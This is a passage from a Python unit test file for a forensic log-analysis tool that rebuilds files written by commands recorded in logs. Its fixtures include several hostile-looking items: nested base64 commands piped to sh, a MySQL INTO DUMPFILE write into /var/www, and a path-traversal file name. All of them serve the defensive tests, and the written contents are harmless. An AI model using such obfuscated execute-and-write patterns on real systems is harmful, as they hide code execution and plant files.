            self.assertEqual(mrows["C:\\Temp\\payload.bin"]["is_binary"], "True")

            # Nested write inside decoded Base64 command
            self.assertIn("/tmp/nested.txt", mrows)
            with open(os.path.join(out_dir, mrows["/tmp/nested.txt"]["exported_path"]), "rb") as fh:
                self.assertEqual(fh.read(), b"nested_secret\n")

            # Path traversal must stay confined strictly inside out_dir
            esc_row = mrows["../../etc/evil_escape.txt"]
            esc_abs = os.path.abspath(os.path.join(out_dir, esc_row["exported_path"]))
            self.assertTrue(esc_abs.startswith(os.path.abspath(out_dir) + os.sep))
            self.assertTrue(os.path.isfile(esc_abs))
            self.assertFalse(os.path.exists(os.path.abspath(os.path.join(out_dir, "../../etc/evil_escape.txt"))))
            self.assertTrue(trace_rebuild.reconstruct_files([]).__len__() == 0)

            # Audit regressions: unclosed heredoc, overwrite-mode tee heredoc,
            # overlapping multi-file timestamps, and file-vs-directory export collision.
            file_a = os.path.join(tmp, "file_a.log")
            file_b = os.path.join(tmp, "file_b.log")
            out_dir2 = os.path.join(tmp, "out_audit")
            with open(file_a, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-12 08:00:00 echo 'from_a_0800' > /tmp/overlap.txt",
                            "2026-12-12 08:01:00 cat << 'EOF' > /tmp/orphan.sh",
                            "2026-12-12 08:02:00 echo 'after_orphan' > /tmp/after.txt",
                            "2026-12-12 08:03:00 tee /tmp/tee_ow.sh << 'EOF'",
                            "echo first",
                            "EOF",
                            "2026-12-12 08:04:00 echo 'file_node' > /tmp/collide",
                            "2026-12-12 08:05:00 echo 'child_node' > /tmp/collide/child.txt",
                        ]
                    )
                    + "\n"
                )
            with open(file_b, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-12 07:50:00 echo 'from_b_0750' > /tmp/b_early.txt",
                            "2026-12-12 08:30:00 echo 'from_b_0830' > /tmp/overlap.txt",
                        ]
                    )
                    + "\n"
                )
            p2 = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    f"web01:sh={file_a}", f"web01:sh={file_b}",
                    "--rebuild-files", out_dir2,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p2.returncode, 0, p2.stderr)
            with open(os.path.join(out_dir2, "manifest.csv"), encoding="utf-8", newline="") as fh:
                m2 = {r["original_path"]: r for r in csv.DictReader(fh)}

            self.assertNotIn("/tmp/orphan.sh", m2)
            self.assertIn("/tmp/after.txt", m2)
            with open(os.path.join(out_dir2, m2["/tmp/after.txt"]["exported_path"]), "rb") as fh:
                self.assertEqual(fh.read(), b"after_orphan\n")
            with open(os.path.join(out_dir2, m2["/tmp/tee_ow.sh"]["exported_path"]), "rb") as fh:
                self.assertEqual(fh.read(), b"echo first\n")
            with open(os.path.join(out_dir2, m2["/tmp/overlap.txt"]["exported_path"]), "rb") as fh:
                self.assertEqual(fh.read(), b"from_b_0830\n")
            with open(os.path.join(out_dir2, m2["/tmp/collide"]["exported_path"]), "rb") as fh:
                self.assertEqual(fh.read(), b"file_node\n")
            with open(os.path.join(out_dir2, m2["/tmp/collide/child.txt"]["exported_path"]), "rb") as fh:
                self.assertEqual(fh.read(), b"child_node\n")

    def test_nested_base64_chinese_markdown_and_higher_layer_redirects(self) -> None:
        from motlhala import trace_rebuild

        def _b64(s: str) -> str:
            return base64.b64encode(s.encode("utf-8")).decode("ascii")

        # 1. 3-layer nested Base64 whose innermost command writes Chinese Markdown via printf -> base64 -d > /test.md
        part1 = "# 测试报告\n"
        c1_l3 = f"printf '%s' '{_b64(part1)}' | base64 -d > /test.md"
        c1_l2 = f"echo '{_b64(c1_l3)}' | base64 -d | sh"
        c1_line = f"2026-12-13 10:00:00 echo '{_b64(c1_l2)}' | base64 -d | sh"

        # 2. 3-layer deep decoded stdout redirected in a HIGHER (outer) layer!
        part2 = "## 章节二：外层重定向\n"
        c2_l2 = f"printf '%s' '{_b64(part2)}' | base64 -d"
        c2_l1 = f"echo '{_b64(c2_l2)}' | base64 -d | sh"
        c2_line = f"2026-12-13 10:01:00 echo '{_b64(c2_l1)}' | base64 -d | sh >> /test.md"

        # 3. Chained 3x base64 -d pipe
        part3 = "## 章节三：三层管道\n"
        c3_b64 = _b64(_b64(_b64(part3)))
        c3_line = f"2026-12-13 10:02:00 printf '%s' '{c3_b64}' | base64 -d | base64 -d | base64 -d >> /test.md"

        # 4. printf '%s\n' | sudo tee -a + printf '\xE4\xB8\xAD\xE6\x96\x87\n' (UTF-8 hex escapes for "中文")
        part4a = "## 章节四\n"
        c4a_line = "2026-12-13 10:03:00 printf '%s\\n' '## 章节四' | sudo tee -a /test.md"
        part4b = "中文\n"
        c4b_line = r"2026-12-13 10:04:00 printf '\xE4\xB8\xAD\xE6\x96\x87\n' >> /test.md"

        # 5. Command substitution writing decoded stdout
        part5 = "结语完成\n"
        c5_line = f"2026-12-13 10:05:00 echo \"$(printf '%s' '{_b64(part5)}' | base64 -d)\" >> /test.md"

        # 6. MySQL INTO DUMPFILE & PowerShell 3-arg UTF-8 WriteAllText
        json_body = '{"status":"完成","count":3}'
        sql_line = f"2026-12-13 10:06:00 SELECT FROM_BASE64('{_b64(json_body)}') INTO DUMPFILE '/var/www/report.json'"
        ps_line = "2026-12-13 10:07:00 [IO.File]::WriteAllText('C:\\Temp\\cn.md', '中文报告', [Text.Encoding]::UTF8)"

        raw_lines = [c1_line, c2_line, c3_line, c4a_line, c4b_line, c5_line, sql_line, ps_line]
        events = [
            trace_rules.TraceEvent(
                event_id=idx,
                ts=ln[:19],
                ts_epoch=float(1000 + idx),
                host="db01",
                source="binlog",
                file="binlog.log",
                line_no=idx,
                text=ln[20:],
                decoded_text="",  # ensure rebuild decodes even when DB decoded_text is empty
            )
            for idx, ln in enumerate(raw_lines, 1)
        ]

        rebuilt = trace_rebuild.reconstruct_files(events)
        by_path = {rf.path: rf for rf in rebuilt}

        self.assertIn("/test.md", by_path, sorted(by_path.keys()))
        test_md = by_path["/test.md"]
        self.assertFalse(test_md.is_binary)
        expected_md = (part1 + part2 + part3 + part4a + part4b + part5).encode("utf-8")
        self.assertEqual(test_md.content_bytes, expected_md, test_md.content_bytes.decode("utf-8", errors="replace"))
        self.assertEqual(test_md.write_count, 6)

        self.assertIn("/var/www/report.json", by_path)
        self.assertEqual(by_path["/var/www/report.json"].content_bytes, json_body.encode("utf-8"))

        self.assertIn("C:\\Temp\\cn.md", by_path)
        self.assertEqual(by_path["C:\\Temp\\cn.md"].content_bytes, "中文报告".encode("utf-8"))

        # Export manifest check preserves UTF-8 cleanly
        with tempfile.TemporaryDirectory(prefix="mh_zh_rb_") as tmp:
            res = trace_rebuild.export_rebuilt_files(rebuilt, tmp)
            self.assertEqual(res["count"], 3)
            with open(res["manifest_json"], encoding="utf-8") as fh:
                mjson = json.load(fh)
            md_entry = next(f for f in mjson["files"] if f["original_path"] == "/test.md")
            with open(os.path.join(tmp, md_entry["exported_path"]), "r", encoding="utf-8") as fh:
                self.assertEqual(fh.read(), expected_md.decode("utf-8"))

    def test_file_rebuild_prefixed_csv_syslog_and_json_logs(self) -> None:
        from motlhala import trace_rebuild

        b64_ok = base64.b64encode(b"embedded_b64_ok\n").decode("ascii")
        events = [
            trace_rules.TraceEvent(
                event_id=1,
                ts="2026-12-13 10:00:00",
                ts_epoch=1001.0,
                host="web01",
                source="csv",
                file="edr.csv",
                line_no=1,
                text="ts=2026-12-13 | user=root | detail=echo 'csv_ok' > /tmp/csv_out.md | host=web01",
            ),
            trace_rules.TraceEvent(
                event_id=2,
                ts="2026-12-13 10:01:00",
                ts_epoch=1002.0,
                host="web01",
                source="syslog",
                file="auth.log",
                line_no=1,
                text="Dec 13 10:01:00 web01 sudo[99]: COMMAND=echo 'sys_ok' > /tmp/sys.md",
            ),
            trace_rules.TraceEvent(
                event_id=3,
                ts="2026-12-13 10:02:00",
                ts_epoch=1003.0,
                host="web01",
                source="audit",
                file="audit.jsonl",
                line_no=1,
                text='{"cmd": "echo \'json_ok\' > /tmp/j.json", "user": "www-data"}',
            ),
            trace_rules.TraceEvent(
                event_id=4,
                ts="2026-12-13 10:03:00",
                ts_epoch=1004.0,
                host="web01",
                source="edr",
                file="edr.log",
                line_no=1,
                text=f"2026-12-13 10:03:00 web01 edr[42]: cmd=echo {b64_ok} | base64 -d > /tmp/b64_pref.txt",
            ),
        ]
        rebuilt = trace_rebuild.reconstruct_files(events)
        by_path = {rf.path: rf for rf in rebuilt}
        self.assertEqual(by_path["/tmp/csv_out.md"].content_bytes, b"csv_ok\n")
        self.assertEqual(by_path["/tmp/sys.md"].content_bytes, b"sys_ok\n")
        self.assertEqual(by_path["/tmp/j.json"].content_bytes, b"json_ok\n")
        self.assertEqual(by_path["/tmp/b64_pref.txt"].content_bytes, b"embedded_b64_ok\n")
        self.assertEqual(by_path["/tmp/b64_pref.txt"].write_count, 1)



if __name__ == "__main__":
    unittest.main()
